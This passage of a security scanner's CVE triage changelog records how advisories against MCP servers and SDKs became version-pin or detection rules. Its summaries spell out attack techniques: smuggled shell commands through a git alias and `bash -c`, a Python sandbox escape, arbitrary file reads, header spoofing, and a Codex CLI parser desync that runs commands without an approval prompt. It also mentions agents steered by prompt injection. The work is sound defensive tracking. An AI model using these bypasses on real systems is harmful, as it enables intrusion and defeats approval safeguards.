is the failure mode a fixture exists to catch, and it did.

**Range boundaries came from Maven Central, not from the advisory prose.** NVD
says "0.7.0 through 0.12.0"; `io.modelcontextprotocol:kotlin-sdk-core` publishes
0.7.0 as its *first* release. The range does not start at 0.7.0 because the bug
was introduced there — it starts there because that is where the module
containing `ReadBuffer.kt` was split out. Recorded in the rule so nobody later
"corrects" the floor down to 0.1.0 on the theory that older releases must also be
affected. There are no releases between 0.12.0 and 0.13.0, so one floor covers
the range with no second arm needed.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-53937 (MCP Kotlin SDK 0.7.0–0.12.0, CVSS 6.2 - `ReadBuffer.append` writes every stdio chunk into a `kotlinx.io.Buffer` with no size cap and only extracts a frame on `\n`, so a peer that never sends a newline grows it until the JVM is OOM-killed; `StdioServerTransport` / `StdioClientTransport` amplify it by queueing raw chunks through a `Channel<ByteArray>(Channel.UNLIMITED)` with no backpressure) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-53937) | **In scope, rule shipped** `AAK-MCP-STDIO-UNBOUNDED-BUFFER-001` (SUPPLY_CHAIN, **MEDIUM**): floor `io.modelcontextprotocol:kotlin-sdk >= 0.13.0`, `introduced=0.7.0`, matching `kotlin-sdk`, `kotlin-sdk-core` and `kotlin-sdk-jvm` and reporting once per manifest. First JVM pin in the repository; new scanner `jvm_mcp_sdk_pins.py` reads `build.gradle`, `build.gradle.kts`, `gradle/libs.versions.toml` and `pom.xml`. (#705) | 2026-09-09 |

## 2026-09-08 (v0.3.96): nine issues close on five pins, and three registry checks changed the fix

The queue carried twelve open `cve-response` issues, eleven of them dated
deferrals. Nine close here. Every one had been dispositioned as *"a bug inside a
third-party server's own binary — AAK scans a consumer's repository and cannot
see it."* That reading is right about the **defect** and wrong about the
**dependency**, which is the thing this scanner has pinned since the 2026-07
wave. Re-reading them against that distinction is what moved them, and then three
registry lookups changed what shipping actually meant.

**`postgres-mcp` has no fixed version.** The deferral said "version floor to
0.3.1+". There is no 0.3.1: upstream's newest tag is v0.3.0 (2025-05-16) and
crystaldba/postgres-mcp#178 — the security issue itself — is still open, so every
published release of that distribution is affected. A floor pointing at a
non-existent version would have told users to upgrade to nothing. Worse, PyPI
carries a separate `postgres-mcp-pro` (0.4.0–0.4.2) with the product's marketing
name and an identical summary string, no declared repository, and no reference
from the upstream project — the obvious "fix" is a package we cannot identify, so
the rule does not name it as an upgrade target. The remediation is a
least-privilege database role instead, because restricted mode is what failed.

**The `postgres-mcp` floor exists to exclude npm, not to promise a fix.** npm
carries an unrelated `postgres-mcp` — a type-safe multi-database MCP server on the
1.0.x line. Presence-only (`floor=None`) would have flagged every one of that
project's dependents, permanently, for someone else's CVE: the MCPHub trap from
the 2026-09-04 wave, arriving from the opposite direction. A 0.4.0 floor separates
the two identities by version line, so the whole vulnerable 0.x distribution fires
and the npm project never does. Both directions are asserted in tests.

**ContextForge's floor is one release above what any open source states.**
CVE-2026-77822 has no CPE range in NVD at all, and the project's GitHub advisory
list stops at a `v1.0.8` patched-version. IBM's own bulletin says affected
`<= v1.0.8`, fixed `v1.0.9`. Taking the floor from either open source alone ships
one release short and reports four vulnerable installs as patched. One floor
covers four CVEs and four issues.

**Langflow's existing pin was quietly wrong.** `AAK-MCP-LANGFLOW-CVE-2026-12940-001`
carried a 1.11.0 floor, correct for the six CVEs it already cited. CVE-2026-9186
affects 1.0.0–1.11.2, so 1.11.0, 1.11.1 and 1.11.2 were being reported as patched
while exposed. Raising the floor on the existing rule — rather than adding a
second langflow pin that would report one dependency twice — is the `@apify`
shape. The three versions are named in a test so a later "simplification" back to
1.11.0 fails loudly.

**#656 (CVSS 10) closes on the pin, and the detector it was waiting for is now
its own issue.** ToolUniverse's unauthenticated `python_code_executor` sandbox
escape has a vendor fix at 1.3.0 — bearer-token auth, loopback bind, hardened
attribute checks. The pin is true today for anyone who depends on the package.
The *generic* deny-list-sandbox detector the deferral was actually waiting on is
a rule to design, not a CVE response, and it was holding a CRITICAL issue open for
five weeks while nothing about that CVE remained unanswered. The rule's
`limitations` field says plainly that this is a dependency pin and not a
sandbox-escape detector, so the coverage claim stays honest.

One issue closes as out of scope: SiYuan (CVE-2026-85580) ships as a desktop
binary and a Docker image. PyPI `siyuan` (0.1.2) is a third-party API client and
npm `siyuan` (1.2.7) is the plugin-API type package — neither is the application,
and both are on version lines that never approach 3.8.2, so a pin on either name
would be a claim about software the dependent does not run.

Two deferrals stay, both dated 2026-09-20, and both for the same reason: #693 and
#699 are one class — a destination taken from MCP configuration and fetched
server-side with no link-local/metadata guard — and one rule covers both. Neither
product is pinnable (OGX is identified by commit; Rowboat's PyPI and npm names are
unrelated projects), so a rule is the only response, and it needs design against
fixtures rather than a pattern bolted on to clear a queue.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-81096 (ToolUniverse <= 1.2.6, CVSS 10 - `python_code_executor` deny-lists attribute names while leaving the attribute-lookup builtins reachable, so a caller walks from a literal's class to its base and enumerates subclasses to reach `subprocess`; the HTTP and MCP servers bind every interface with debugging on and no authentication) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-81096) | **In scope, rule shipped** `AAK-MCP-TOOLUNIVERSE-CVE-2026-81096-001` (SUPPLY_CHAIN, **CRITICAL**): floor `tooluniverse >= 1.3.0`, the release that adds bearer-token auth, defaults the bind to loopback and hardens the attribute checks. The rule's `limitations` states it is a dependency pin, not a deny-list-sandbox detector; that detector is tracked separately. (#656) | 2026-09-08 |
| CVE-2026-77822 / CVE-2026-18905 / CVE-2026-18486 / CVE-2026-18489 (IBM ContextForge MCP Gateway <= 1.0.8 - DNS-rebind SSRF via the A2A invoke endpoint and during tool invocation, improper jq-filter validation leaking credentials, and the Translate utility exposing data to the wrong session) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-77822) | **In scope, rule shipped** `AAK-MCP-CONTEXTFORGE-CVE-2026-77822-001` (SUPPLY_CHAIN, **HIGH**): floor `mcp-contextforge-gateway >= 1.0.9`. One floor, four CVEs, four issues. The floor comes from IBM's bulletin — NVD carries no CPE range for CVE-2026-77822 and the GitHub advisory list stops at v1.0.8, so either open source alone would have shipped one release short. (#691, #692, #696, #697) | 2026-09-08 |
| CVE-2026-85620 (Postgres MCP Pro 0.3.0, CVSS 8.6 - restricted mode applies function-name validation to plain calls but not to `RangeFunction` nodes, so `pg_read_file` through FROM-clause syntax reads arbitrary files) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-85620) | **In scope, rule shipped** `AAK-MCP-POSTGRESMCP-CVE-2026-85620-001` (SUPPLY_CHAIN, **HIGH**): **no fixed release** — upstream issue #178 is open and v0.3.0 is still the newest tag, so the whole published 0.x line fires. The 0.4.0 floor exists to exclude the unrelated npm `postgres-mcp` (1.0.x), not to promise a fix; PyPI `postgres-mcp-pro` is deliberately not named as an upgrade target. Remediation is a least-privilege database role. (#690) | 2026-09-08 |
| CVE-2026-85787 (awslabs postgres-mcp-server < 1.1.7, CVSS 6.5 - incomplete disallowed-input list in SQL validation lets crafted SQL write beyond read-only scope) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-85787) | **In scope, rule shipped** `AAK-MCP-AWSPOSTGRES-CVE-2026-85787-001` (SUPPLY_CHAIN, **MEDIUM**): floor `awslabs.postgres-mcp-server >= 1.1.7`, the vendor's stated fix. (#698) | 2026-09-08 |
| CVE-2026-86439 (knowns < 0.30.0, CVSS 8.8 - the MCP doc and memory tools take a filesystem path from tool arguments without confining it to the project directory, so traversal reads, creates, overwrites and deletes files anywhere the process can reach) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-86439) | **In scope, rule shipped** `AAK-MCP-KNOWNS-CVE-2026-86439-001` (SUPPLY_CHAIN, **HIGH**): floor npm `knowns >= 0.30.0`, `introduced=0.1.1`. The bound is a name-collision fix, not a range statement: PyPI carries an unrelated `knowns` whose only release is 0.1.0, and npm's history also starts at 0.1.0, so bounding at 0.1.1 trades npm's single 0.1.0 release for never flagging the stub — 86 of 87 real versions still fire. (#703) | 2026-09-08 |
| CVE-2026-9186 (IBM Langflow OSS 1.0.0-1.11.2, CVSS 6.5 - a spoofed `X-Forwarded-For: 127.0.0.1` satisfies the localhost-only guard on MCP-config installation, so a remote authenticated attacker writes arbitrary IDE config files such as `~/.cursor/mcp.json`) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-9186) | **In scope, existing pin floor moved** `AAK-MCP-LANGFLOW-CVE-2026-12940-001` from 1.11.0 to 1.11.3. The old floor called 1.11.0, 1.11.1 and 1.11.2 patched while all three are affected. Same package, same rule id — a second langflow pin would report one dependency twice. Note the asymmetry: AAK cannot see Langflow's header-trust bug, but the *outcome* — an attacker-written `.cursor/mcp.json` — is exactly what the MCP-config scanners already flag in the repository that receives it. (#695) | 2026-09-08 |
| CVE-2026-85580 (SiYuan < 3.8.2, CVSS 6.5 - case-sensitive path matching in the MCP file-access handler lets `PublishAccess.json` read the guarded `publishAccess.json` on Linux) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-85580) | **Out of scope, no pinnable artifact.** SiYuan ships as a desktop binary and a Docker image. PyPI `siyuan` (0.1.2) is a third-party API client and npm `siyuan` (1.2.7) is the plugin-API type package; neither is the application, and both sit on version lines that never approach 3.8.2, so a pin on either name would report a CVE in software the dependent does not run. Closed `not planned`. (#694) | 2026-09-08 |

## 2026-09-04 (v0.3.94): the deferral queue, drained by two registry lookups

Eleven issues carried `cve-deferred` with a dated target. Nine of them are closed
here, and what unblocked them was not more time — it was checking a registry.

The MCPHub batch (eight advisories against one product) was held on a single
question: is PyPI `mcphub` the same project as npm `@samanhappy/mcphub`? It is
not. The npm package is a self-hosted MCP gateway on the 1.0.x line (latest
1.0.34); the PyPI package is Cognitive-Stack's framework-integration library on
0.1.x (latest 0.1.11), different author, different repository. That matters more
than it sounds: PyPI `mcphub` will never reach a 1.0.32 floor, so a bare-token pin
would not misfire occasionally, it would flag **every dependent, permanently**,
for a CVE in software they do not run. The pin is keyed on the scoped npm name and
a test asserts nothing fires on the PyPI package.

The n8n advisory carried the other kind of trap. CVE-2026-85166 reads "before
2.35.4 **and** 2.36.x before 2.36.2", and a single floor at 2.35.4 clears 2.36.0
and 2.36.1 — which sort above it and are still vulnerable. That is the same
two-branch shape as CVE-2026-65594, so the pin gains a second `introduced`-bounded
arm under the same rule id rather than a fourth n8n rule. A test states the bug in
the form it would have shipped in, so a later "simplification" back to one arm
fails loudly instead of going quiet.

Two deferrals stay deferred. CVE-2026-81096's sandbox-escape half needs a detector
class that does not exist yet (target 2026-09-30), and it is the only one left.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-79743 … CVE-2026-79750 (MCPHub, eight advisories in one batch - `PUT /api/system-config` with no authorization check (< 1.0.29); prompt/resource controllers with no role check on mutating routes (< 1.0.32); a `servers`-scoped bearer key accepted against a group route (< 1.0.31); non-admin ownership scoping enforced on list views but not everywhere (< 1.0.30); `POST /api/servers` creating server entries whose command is executed (< 0.12.15, CVSS 9.9); the MCPB upload handler trusting `manifest.json`'s `name` from an uploaded ZIP (< 0.12.13); and a custom `isBlockedIpv6` in `src/utils/ssrf.ts` that does not cover the address forms it needs to (< 1.0.32)) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-79748) | **In scope, rule shipped** `AAK-MCP-MCPHUB-CVE-2026-79748-001` (SUPPLY_CHAIN, **CRITICAL**): floor `@samanhappy/mcphub >= 1.0.32`, the highest of the eight fix versions, so one pin covers all eight rather than reporting one dependency eight times. **Keyed on the scoped npm name only** — PyPI `mcphub` is an unrelated project (Cognitive-Stack, 0.1.x) and a bare-token pin would flag its dependents forever for someone else's CVE. That identity question is what the deferral was held open on. (#671–#678) | 2026-09-04 |
| CVE-2026-85166 (`n8n` < 2.35.4 and 2.36.x < 2.36.2 - nodes that execute an inline sub-workflow accept a credential reference in their inline workflow JSON without checking that the author owns it, and MCP is one of the named write paths, so a shared-workflow editor plants a node whose secret is resolved when the workflow later runs under an identity holding it) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-85166) | **In scope, existing pin floor moved** `AAK-MCP-N8N-CVE-2026-72768-001` from 2.34.1 to 2.35.4, **plus a second arm** at 2.36.2 bounded to `introduced=2.36.0`. The second arm is the whole point: 2.36.0 and 2.36.1 sort *above* 2.35.4 and are still affected, so a single floor would have read them as patched. Same shape as CVE-2026-65594's two-branch fix; still one n8n rule id, not a fourth. Both fix versions published on npm (latest 2.37.10). (#683) | 2026-09-04 |
| CVE-2026-81845 (`mcp-sequential-thinking` <= 0.5.0, CVSS 3.1 6.3 - `import_session` / `export_session` in `mcp_sequential_thinking/server.py` take a `file_path` argument and do not confine it to a session directory, so a caller reads or writes arbitrary host paths; both are ordinary MCP tools, so the caller is anything that can steer tool selection) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-81845) | **In scope, rule shipped** `AAK-MCP-SEQTHINKING-CVE-2026-81845-001` (SUPPLY_CHAIN, **MEDIUM**): floor `mcp-sequential-thinking >= 0.6.0` (patch 2fad3ee, published on PyPI; latest 0.6.1). The straightforward one in this batch, and kept as the control that the other two are measured against. (#664) | 2026-09-04 |

## 2026-09-02 (v0.3.92): three guards that were present and wrong

The queue was 16. Every one was read against NVD, in CVSS order, and put in exactly
one bucket: three NEW-RULE, twelve DEFERRED with a target date, one OUT-OF-SCOPE.

The three that got rules have the same shape as each other, and it is not the shape
the corpus was built for. Every SSRF rule here asks whether an allow-list exists.
Every DoS rule asks whether a size limit exists. Every approval rule asks whether a
check exists. In all three of these the thing exists. It is just wrong, and a
detector keyed on absence cannot see a defence that is present and broken.

Each shape was scanned against the whole engine before a rule was written. Nothing
fired for any of the three, so no existing rule was extended and none was
duplicated.

Two deferrals stayed deferrals for the opposite reason. CVE-2026-81102 and
CVE-2026-37006 need `AAK-DNS-REBIND-001` and the transport rules widened to Python
FastMCP and to WebSocket. Those are the same claims over a language and a transport
the detectors do not currently read, so they get a scanner path, not a second rule
id.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-80347 (`mcp-fetch`, CWE-918, CVSS 3.1 7.5 - `isSafeUrl` reads `.hostname` off a parsed URL, which keeps the brackets WHATWG puts round an IPv6 literal, and hands `[::1]` to `net.isIP`, which returns 0 for a bracketed value; the private-address branch is skipped and the guard falls through to its default-allow tail) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-80347) | **In scope, rule shipped** `AAK-SSRF-BRACKETED-HOST-001` (TRANSPORT_SECURITY, **HIGH**). The allow-list is present, which is why `AAK-MCP-SSRF-001` (no allow-list) and `AAK-LANGCHAIN-SSRF-REDIR-001` (redirect past a guard) both stay silent - verified by scanning the shape, not inferred. **JS/TS only**: Python's `urlsplit().hostname` strips the brackets before you see them, so the same code is not vulnerable there and is deliberately not flagged. Single-file pattern detection, no data flow. Benign fixture is the same guard calling `.replace(/^\[\|\]$/g, "")` first. (#649) | 2026-09-02 |
| CVE-2026-84289 (`hermes-agent` <= 0.18.2, CWE-400 + CWE-789, CVSS 3.1 4.3 / CVSS 4.0 2.1 - `list_tools` in `tools/mcp_tool.py` reads every tool an upstream server returns into memory and builds a catalogue from it, with no bound on tool count or schema size) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-84289) | **In scope, rule shipped** `AAK-MCP-TOOLS-LIST-UNBOUNDED-001` (MCP_CONFIG, **MEDIUM**). `AAK-MCP-016` looked like the match and is not: it bounds the **inbound request body**, and this allocation is driven by the **upstream response**, a value arriving from the other direction that no body-size limit touches. A test asserts `AAK-MCP-016` does not fire on this shape, so if that ever changes somebody has to decide which rule owns it rather than both firing. Any bound clears it - a slice, a length check, a `max_*`, a `break`. (#681) | 2026-09-02 |
| CVE-2026-19591 (OpenAI Codex CLI / Codex Desktop, CWE-150 - the command-safety parser interpreted PowerShell's stop-parsing token `--%` differently from PowerShell itself, so a command classified as safe ran a different command; a file-writing git command executes with no approval prompt and can rewrite Codex's own configuration, which is loaded on the next start) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-19591) · [upstream PR](https://github.com/openai/codex/pull/22643) | **In scope, rule shipped** `AAK-APPROVAL-PARSER-DESYNC-001` (TRUST_BOUNDARY, **HIGH**). A third route to an approval bypass, and the two near neighbours cover the other two: `AAK-POLICY-TRUNCATION-001` needs the value **cut to a fixed length**, `AAK-MCP-ARGV-TOCTOU-001` needs the argv **rebuilt after** the check. Here it is neither - the checker and the shell read the same bytes and disagree. **Scope stated rather than implied**: this knows one interpreter's stop-parsing token, not every shell's grammar, and a gate in front of bash is not flagged. Claiming to know every shell's parser is a claim a pattern scan cannot make. (#679) | 2026-09-02 |
| CVE-2026-81846 (runZero Platform MCP service, CWE-639, CVSS 3.1 3.5 - authorization bypass through a user-controlled key, fixed server-side in 5.1.260826.0) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-81846) · [advisory](https://www.runzero.com/advisories/runzero-mcp-findings-summaries-data-leak-cve-2026-81846) | **Out of scope** - and a genuine MCP surface, which is why it is written down rather than waved off. runZero Platform is a hosted product: `runzero` resolves on neither npm nor PyPI, there is no `@runzero/mcp`, and the fix landed on the vendor's side. Nothing in a user's own repository can be pinned, patched or detected for it. Re-triageable if runZero ever ships a self-hosted MCP component through a registry this scanner reads. (#680) | 2026-09-02 |

## 2026-08-31 (v0.3.91): the credential that points the wrong way

A CVSS 10.0 that the project's own no-auth rule read as authenticated.

`AAK-MCP-HTTP-NOAUTH-SERVER-001` asks whether a file contains any authentication
marker, and `_AUTH_MARKER_RE` counts a bare `Authorization:`. An MCP server that
attaches an operator token to its **upstream** calls satisfies that test while
authenticating nobody inbound, so the generic rule stands down on exactly the
shape that matters. The advisory says it in one line: *"The environment variable
is an outbound Argo CD credential. It does not authenticate the caller."*

The second half is the bind. The generic rule needs a literal `0.0.0.0` or `::`;
argocd-mcp has neither. `app.listen(port)` at `src/server/transport.ts:166` binds
every interface **because the host argument is absent** — a Node semantic, and
one that leaves no string for a grep to find. That asymmetry is now written into
the scanner: the implicit bind is inferred for JS/TS only, because `uvicorn.run`
and `Flask.run` default to loopback and inferring it in Python would invent
findings.

Both halves were checked before the rule was written rather than asserted: on the
advisory's own snippet the engine reported only `AAK-DNS-REBIND-001`, and an
operator who fixed just that would still have been fully exploitable from the LAN.

Keyed on the conjunction, not the package. Nothing in the rule text says argocd,
and `tests/test_cve_2026_82456_transport_session_unauth.py` asserts it — so the
next server of this shape needs no new rule and no pin. The two rules are disjoint
by construction: this one stands down wherever the generic rule would fire itself,
which is also under test.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-82456 (`argocd-mcp` 0.8.0, CWE-1327 + CWE-306 + CWE-346, CVSS 3.1 and 4.0 both **10.0** - the HTTP transport binds every interface and creates MCP sessions with no caller credential; `src/server/transport.ts:73-91` reads `req.headers['x-argocd-api-token'] \|\| process.env.ARGOCD_API_TOKEN \|\| ''`, so a caller who sends nothing is served with the operator's token and can `create_application` against an attacker repository then `sync_application` it onto the destination cluster) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-82456) · [GHSA-rp45-5x3v-48mr](https://github.com/argoproj-labs/mcp-for-argocd/security/advisories/GHSA-rp45-5x3v-48mr) | **In scope, rule shipped** `AAK-MCP-TRANSPORT-SESSION-UNAUTH-001` (TRANSPORT_SECURITY, **CRITICAL**). A family rule, not a pin: it fires on the conjunction of an MCP HTTP transport, an any-interface bind (explicit `0.0.0.0`/`::`, **or** a JS/TS `.listen(port)` with the host omitted), and a credential that points outward — either an environment token spent on upstream requests with no inbound check, or the published fallback chain, where an inbound header read is optional at runtime. **Detection is a single-file source pattern, not data flow**: it does not prove the environment value reaches the outbound call, and an inbound check applied from a separate middleware module is not seen. Both limits are on the rule's `limitations` field, so they reach a SARIF reader. Deliberately disjoint from `AAK-MCP-HTTP-NOAUTH-SERVER-001`, which keeps the no-credential-at-all case; `AAK-DNS-REBIND-001` fires alongside and should, since a missing Host allow-list and a missing inbound credential are different defects with different fixes. No version pin: `argocd-mcp` is fixed in 0.9.0 and a pin would cover one package, where the conjunction covers the shape. SARIF `security-severity` is **9.5**, the repo's CRITICAL band constant — AAK derives that score from the severity band for all rules and carries no per-rule CVSS field, so the advisory's 10.0 is recorded here and in `cve_references` rather than in the SARIF property. Zero hits on the 536-server benign slice (`make fp-check`). Positive and negative fixtures in `tests/test_cve_2026_82456_transport_session_unauth.py`; the negative is the same file with `app.listen(port, "127.0.0.1")`. (#667) | 2026-08-31 |

## 2026-08-26 (v0.3.90): thirteen open issues, and severity decided none of them

Thirteen `cve-response` issues had accumulated. An open-CVE backlog on the public
tracker of a security scanner is its own credibility problem, but closing them without
reading them would only move it, so each was read against NVD and its upstream advisory
and put in exactly one of three buckets: pinned (5), already covered (3), out of scope (5).

Severity decided nothing. The two CRITICALs went opposite ways from each other — one is
pinned, and the other was already covered by a rule shipped a month earlier. Three HIGHs
closed with no rule at all, because the vulnerable code is not published anywhere this
detector reads.

**The mcp-shell trio is the row to read twice.** Three advisories, `mcp-shell` exists on
**both** npm and PyPI, and neither is the vulnerable artifact: the advisory describes Go
(`security.go`, `config.go`, `cmd/server/main.go`) fixed at 0.6.0, npm `mcp-shell` tops
out at **0.1.3** with no repository URL, and PyPI `mcp-shell` is `hdresearch/py-mcp-shell`
at **0.0.1**. A 0.6.0 floor on either fires on 100% of their releases and never on the
server the CVE is about. Two registries carrying the name is what makes the wrong pin
look obvious, which is why it is written down.

Dispositions pinned in `tests/test_cve_triage_2026_08_26.py`.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-55546 (`qwed-mcp` < 0.2.1, CWE-94, CVSS 3.1 9.8 - `verify_math_expression()` passes the attacker-controlled `expression` and `claimed_result` into SymPy `parse_expr()` after only rewriting `^` to `**`, with no `global_dict`/`local_dict` pinning, no builtins removal and no AST validation; `parse_expr()` evaluates through `eval()`) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-55546) · [fix commit](https://github.com/QWED-AI/qwed-mcp/commit/362e61892052e250c56cb1ee852024d6f98c467b) | **In scope, pinned** `AAK-MCP-QWED-CVE-2026-55546-001` (SUPPLY_CHAIN, CRITICAL): floor `qwed-mcp >= 0.2.1`, PyPI identity confirmed against the advisory's repo (`QWED-AI/qwed-mcp`). Worth stating plainly: the **source shape was already covered** — `AAK-MCP-TOOL-UNSAFE-EVAL-001` names unpinned `parse_expr` explicitly, and scanning a reconstruction of this handler fires it. The pin adds the dependency surface, so a project consuming the package without vendoring its source is covered too; the two report different things about different files and do not double-count. (#639) | 2026-08-26 |
| CVE-2026-55640 (`nextcloud-mcp-server` < 0.117.2, CWE-306, CVSS 3.1 9.1 - `POST /webhooks/nextcloud` has no authentication because `WEBHOOK_SECRET` defaults to `None` and startup validation does not require it) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-55640) · [GHSA-8vh3-g2qg-2h2c](https://github.com/cbcoutinho/nextcloud-mcp-server/security/advisories/GHSA-8vh3-g2qg-2h2c) | **In scope, pinned** `AAK-MCP-NEXTCLOUD-CVE-2026-55640-001` (SUPPLY_CHAIN, CRITICAL): floor `nextcloud-mcp-server >= 0.117.2`, PyPI identity confirmed (`cbcoutinho/nextcloud-mcp-server`). The shape is fail-open-by-default rather than a missing check — the code *has* a secret and the default value disables it, which is why the remediation says to fail startup on an unset secret rather than to "add auth". (#643) | 2026-08-26 |
| CVE-2026-55557 (`browse-mcp` < 0.8.2 - `browser_download` writes a fetched body to `join(save_dir, filename)` without validating the caller-supplied `save_dir`; `browser_save_state`/`browser_load_state` honour a caller path unchanged) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-55557) | **In scope, pinned** `AAK-MCP-BROWSEMCP-CVE-2026-55557-001` (SUPPLY_CHAIN, HIGH): floor `browse-mcp >= 0.8.2`. The pinned artifact is the **npm** package (`That1Drifter/browse-mcp`, "Headless-browser MCP server", line ending at 0.8.2 = the fix). PyPI carries an unrelated `browse-mcp` — an academic-paper search server (`LinXueyuanStdio`) on a 0.1.x line that never approaches this floor, which is what shows they are different projects. Bounded regex, so `browse-mcp-client`-style siblings stay quiet. The realistic exploit path is an agent steered by indirect prompt injection, not a hostile operator. (#644) | 2026-08-26 |
| CVE-2026-55637 (`genieacs-mcp` < 0.3.2 - the Streamable-HTTP `/mcp` listener starts unauthenticated on the default `127.0.0.1:8080` when `MCP_AUTH_TOKEN` is unset, and validates neither `Host` nor `Origin`) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-55637) | **In scope, pinned** `AAK-MCP-GENIEACS-CVE-2026-55637-001` (SUPPLY_CHAIN, HIGH): floor `genieacs-mcp >= 0.3.2`, npm identity confirmed (`GeiserX/genieacs-mcp`). The advisory describes Go source, and the project ships that binary through npm — the registry artifact is the same project, which is what makes it pinnable where the mcp-shell rows below are not. Loopback is not a boundary against a browser: DNS rebinding reaches the tool surface of a TR-069 ACS bridge. (#645) | 2026-08-26 |
| CVE-2026-55609 (`sublinear-time-solver` < 1.6.0 and `consciousness-explorer` < 1.1.2 - `export_state`/`import_state` in `src/consciousness-explorer/mcp/server.js` pass the caller-controlled `filepath` to filesystem operations unrestricted) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-55609) | **In scope, pinned** `AAK-MCP-SUBLINEAR-CVE-2026-55609-001` (SUPPLY_CHAIN, HIGH): one advisory, two npm packages, **two different floors** (1.6.0 and 1.1.2) under one rule id — the `@agenticmail` shape. A single floor would either miss `consciousness-explorer` 1.1.1 or fire on every `sublinear-time-solver` below 1.6.0 for the wrong reason. Both repos confirmed under `ruvnet/`. (#646) | 2026-08-26 |
| CVE-2026-55532 (CVSS 7.6), CVE-2026-55529 (6.9), CVE-2026-55531 (6.5) — `praisonai` < 4.6.58: `_validate_origin` uses `startswith`, so `localhost.attacker.com` satisfies the localhost allowlist and an unauthenticated page reaches `tools/call`; plus unbounded `_sessions` growth per `initialize` | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-55532) | **In scope, already covered - no rule change.** `AAK-MCP-PRAISONAI-CVE-2026-61427-001` has carried a floor of `>= 4.6.78` since the 2026-07 wave, which is **above** this fix at 4.6.58, so every version these three affect already fires. All three are added to that rule's `cve_references` so the coverage is auditable, and none gets a pin of its own: two pins on one package report one dependency twice — the trap the CKAN rule was created to avoid. `test_the_praisonai_floor_still_sits_above_the_new_fix` fails if the floor is ever lowered, so the coverage cannot disappear quietly. (#638, #636, #637) | 2026-08-26 |
| CVE-2026-55582 (8.4), CVE-2026-55581 (8.4), CVE-2026-55580 — `mcp-shell` < 0.6.0: `git -c alias.pwn=!<cmd>` clears the metacharacter check (`!` is absent from `containsShellMetacharacters`), `/bin/bash -c <cmd>` clears it because only the first token is validated, and `Security.Enabled` initialises to `false` so the documented bare-binary deployment runs with no policy at all | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-55582) | **Out of scope** - and this is the row that looks most like it should not be. The advisory describes **Go** (`security.go`, `config.go`, `cmd/server/main.go`) with a fix at 0.6.0, and `mcp-shell` exists on **both** registries this detector reads — which is exactly what makes the wrong pin look obvious. Neither is it: npm `mcp-shell` tops out at **0.1.3** and carries no repository URL, PyPI `mcp-shell` is `hdresearch/py-mcp-shell` at **0.0.1**, and a 0.6.0 floor on either would fire on 100% of their releases while never reaching the vulnerable server. No `go.mod` reader in `_CANDIDATE_NAMES`, so the real artifact is out of reach. Nor is the shape covered: `AAK-MCP-002` and the `AAK-MCP-STDIO-CMD-INJ-*` family inspect the *configured server command*, not a Go server's own internal allowlist. Revisit if a Go manifest reader lands. (#642, #641, #640) | 2026-08-26 |
| CVE-2026-79786 (CVSS 7.1 - Coroot's unauthenticated MCP OAuth dynamic-client-registration endpoint accepts any syntactically valid redirect URI, so an attacker registers a client pointing at their own host, sends an authorization URL to a signed-in user, and exchanges the captured code for a token) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-79786) | **Out of scope** - Coroot ships as a Go binary and a container image; `coroot` resolves on neither PyPI (404) nor npm (404), so no file `_CANDIDATE_NAMES` opens carries its version. The posture half is partly visible from a config — an MCP OAuth surface is what `AAK-OAUTH-008` reports on — but unvalidated redirect-URI registration is server-side behaviour a config scan cannot see. Upgrade per the vendor advisory. (#647) | 2026-08-26 |
| CVE-2026-53965 (MCP PHP SDK / Composer `mcp/sdk` 0.5.0-0.7.0 - the HTTP client transport appends each SSE chunk to an unbounded in-memory buffer, flushed only on a `\n\n` delimiter, so a hostile server streams until memory is exhausted) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-53965) | **Out of scope** - Composer/PHP. The same ecosystem boundary recorded for the Splunkbase `.spl` app, ArcadeDB and Spring AI on Maven, and BetterLinks on wordpress.org: there is no PHP semantic analysis here and `composer.json` is not in `_CANDIDATE_NAMES`. Recorded again rather than pointed at, because a reader hitting this row should not have to find the earlier ones to learn why. (#648) | 2026-08-26 |

## 2026-08-25 (v0.3.89, later): a real MCP server, and a bug that is not in it

The interesting row this week. Every quick reason to dismiss this one is wrong, and
the reason that closes it is narrow.

The product is named "... Affiliate Link Manager **& MCP**", which reads like the
Splunkbase name-collision shape — a familiar acronym bolted onto a product title.
It is not. The plugin ships a genuine MCP implementation: `includes/Mcp/Mcp_Server.php`,
`Mcp_Tools.php`, `Mcp_OAuth.php`, `Mcp_Pairing.php`, `Mcp_Rate_Limiter.php`,
`Mcp_Self_Test.php`. Dismissing it as branding would have been wrong, and would have
set up a future reader to wave off a genuine MCP CVE in this plugin.

What actually closes it is that **the vulnerability is not in that surface**. Recorded
so the distinction survives: a product having an MCP server does not make every CVE in
